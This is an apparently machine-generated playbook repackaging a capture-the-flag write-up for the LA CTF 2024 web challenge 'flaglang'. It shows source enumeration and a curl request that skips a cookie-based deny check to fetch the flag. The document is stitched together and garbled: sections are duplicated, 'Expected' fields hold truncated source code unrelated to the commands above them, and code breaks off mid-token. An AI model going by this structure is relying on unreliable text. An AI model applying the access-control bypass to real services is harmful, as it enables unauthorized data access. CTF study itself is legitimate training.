# flaglang

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F3FE6568BECD566`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2024/web/flaglang/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/flaglang/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LA CTF 2024
**Difficulty:** 

## Description

607 solves / 133 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

607 solves / 133 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for flaglang and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation

## Tools

burpsuite, curl, netcat, file

## Phases

### enumeration: Enumeration

Index page: In here, we can get the translated version of the word "Hello world" from English to many different languages: Burp Suite HTTP history: When we selected a country, it'll send a GET request to /view with parameter name country and value asynchronously. By playing around, I found that there's a "country" called Flagistan: When I select that option, it just gave me the flag?? Uhhh... Pretty sure its unintended?... To figure out why, let's dive into the source code of this web applicatio

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/flaglang)-[2024.02.19|10:13:45(HKT)]
└> file flaglang.zip
flaglang.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/flaglang)-[2024.02.19|10:13:46(HKT)]
└> unzip flaglang.zip
Archive:  flaglang.zip
  inflating: Dockerfile
  inflating: package.json
  inflating: package-lock.json
   creating: src/
  inflating: src/index.html
  inflating: src/app.js
  inflating: src/countries.yaml
   creating: src/assets/
  inflating: src/assets/style.css
  inflating: src/assets/flag.js
```

**Expected:** const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const express = require('express');
const cookieParser = require('cookie-parser');
const yaml = require('yaml');

const yamlPath = path.join(__dirname, 'countries.yaml');
const countryData = yaml.parse(fs.readFileSync(yamlPath).toString());
const countries = new Set(Object.keys(countryData));
const countryList = JSON.stringify(btoa(JSON.stringify(Object.keys(countryData))));

const isoLookup = Object.fromEntries([...countries].map(name => [
  countryData[name].iso,
  {...countryData[name], name }
]));
[...]
app.get('/', (req, res) => {
  const template = fs.readFileSync(path.join(__dirname, 'index.html')).toString();
  const iso = req.signedCookies.iso || 'US';
  const country = isoLookup[iso];
  res
    .status(200)
    .type('html')
    .send(template
      .replaceAll('$msg$', country.msg)
      .replaceAll('$name$', country.name)
      .replaceAll('$iso$', country.iso)
      .replaceAll('$coun
...
%YAML 1.1
---
Flagistan:
  iso: FL
  msg: ""
  password: ""
  deny: 
    ["AF","AX","AL","DZ","AS","AD","AO","AI","AQ","AG","AR","AM","AW","AU","AT","AZ","BS","BH","BD","BB","

### enumeration: Enumeration (command 2)

Index page: In here, we can get the translated version of the word "Hello world" from English to many different languages: Burp Suite HTTP history: When we selected a country, it'll send a GET request to /view with parameter name country and value asynchronously. By playing around, I found that there's a "country" called Flagistan: When I select that option, it just gave me the flag?? Uhhh... Pretty sure its unintended?... To figure out why, let's dive into the source code of this web applicatio

```javascript
app.get('/view', (req, res) => {
  if (!req.query.country) {
    res.status(400).json({ err: 'please give a country' });
    return;
  }
  if (!countries.has(req.query.country)) {
    res.status(400).json({ err: 'please give a valid country' });
    return;
  }
  const country = countryData[req.query.country];
  const userISO = req.signedCookies.iso;
  if (country.deny.includes(userISO)) {
    res.status(400).json({ err: `${req.query.country} has an embargo on your country` });
    return;
  }
  res.status(200).json({ msg: country.msg, iso: country.iso });
});
```

**Expected:** const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const express = require('express');
const cookieParser = require('cookie-parser');
const yaml = require('yaml');

const yamlPath = path.join(__dirname, 'countries.yaml');
const countryData = yaml.parse(fs.readFileSync(yamlPath).toString());
const countries = new Set(Object.keys(countryData));
const countryList = JSON.stringify(btoa(JSON.stringify(Object.keys(countryData))));

const isoLookup = Object.fromEntries([...countries].map(name => [
  countryData[name].iso,
  {...countryData[name], name }
]));
[...]
app.get('/', (req, res) => {
  const template = fs.readFileSync(path.join(__dirname, 'index.html')).toString();
  const iso = req.signedCookies.iso || 'US';
  const country = isoLookup[iso];
  res
    .status(200)
    .type('html')
    .send(template
      .replaceAll('$msg$', country.msg)
      .replaceAll('$name$', country.name)
      .replaceAll('$iso$', country.iso)
      .replaceAll('$coun
...
%YAML 1.1
---
Flagistan:
  iso: FL
  msg: ""
  password: ""
  deny: 
    ["AF","AX","AL","DZ","AS","AD","AO","AI","AQ","AG","AR","AM","AW","AU","AT","AZ","BS","BH","BD","BB","

### exploitation: Exploitation

So, to get the flag, we can just send a GET request to /view with parameter country=Flagistan without any cookies. In my case, when I first explore the web application, there's no cookies have been set: Which is very weird, the iso cookie should be set when I first visited the index page (/). Anyway, based on the information in above, we can get the flag! (Get the flag in a beautiful way using jq): Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/flaglang)-[2024.02.19|10:37:29(HKT)]
└> curl -s https://flaglang.chall.lac.tf/view?country=Flagistan | jq -r '.msg'
<REDACTED_FLAG>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/flaglang)-[2024.02.19|10:14:10(HKT)]
└> curl https://flaglang.chall.lac.tf/view?country=Flagistan
{"msg":"<REDACTED_FLAG>","iso":"FL"}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2024/web/flaglang/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/flaglang/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
